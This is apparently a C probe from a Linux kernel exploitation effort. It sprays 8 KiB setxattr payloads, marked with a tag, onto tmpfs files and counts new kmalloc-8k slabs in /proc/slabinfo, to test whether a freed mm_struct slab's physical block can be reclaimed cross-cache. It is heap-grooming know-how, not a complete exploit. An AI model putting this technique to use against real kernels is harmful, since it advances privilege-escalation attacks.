/* Can a kmalloc-8k slab be made to occupy a specific 32 KiB physical block?
 *
 * Both mm_struct and kmalloc-8k use order-3 slabs (32 KiB, 8 pages), so when the
 * target mm_struct slab is discarded its 32 KiB block goes back to the order-3
 * free list, and the next kmalloc-8k slab may take exactly that block.
 *
 * This probe verifies the physical placement by translating the xattr payload's
 * kernel page through... we cannot (kernel VA).  Instead: allocate a large
 * anonymous buffer, get its PFN range from pagemap, then show whether a
 * kmalloc-8k slab allocation ever lands inside that range -- proving the two
 * allocators draw from the same physical pool in a comparable way.
 *
 * Simpler and sufficient: report how many new order-3 slabs appear per setxattr
 * batch, which is what the reclaim depends on.
 */
#define _GNU_SOURCE
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#define PAYLOAD 8192
#define CALLS 64

static long slabs(const char *name)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    if (!f) return -1;
    char line[1024], n[64];
    long a, t, r = -1;
    while (fgets(line, sizeof line, f))
        if (sscanf(line, "%63s %ld %ld", n, &a, &t) == 3 && !strcmp(n, name)) { r = t; break; }
    fclose(f);
    return r;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    mkdir("/tmp/o3", 0700);
    mount("tmpfs", "/tmp/o3", "tmpfs", 0, "size=32m");

    long before = slabs("kmalloc-8k");
    printf("[o3] kmalloc-8k slabs before = %ld\n", before);

    char *v = malloc(PAYLOAD);
    memset(v, 0x41, PAYLOAD);
    *(unsigned long *)v = 0x4d4d5245434c3031ul;

    int made = 0;
    for (int i = 0; i < CALLS; i++) {
        char p[64], nm[32];
        snprintf(p, sizeof p, "/tmp/o3/f%d", i);
        snprintf(nm, sizeof nm, "security.k%d", i);
        int fd = open(p, O_CREAT | O_RDWR, 0600);
        if (fd < 0) break;
        close(fd);
        if (setxattr(p, nm, v, PAYLOAD, 0) < 0) break;
        made++;
        if ((i + 1) % 4 == 0)
            printf("[o3] after %d setxattr: kmalloc-8k slabs=%ld\n", i + 1,
                   slabs("kmalloc-8k"));
    }
    printf("[o3] made=%d, slabs %ld -> %ld\n", made, before, slabs("kmalloc-8k"));
    return 0;
}
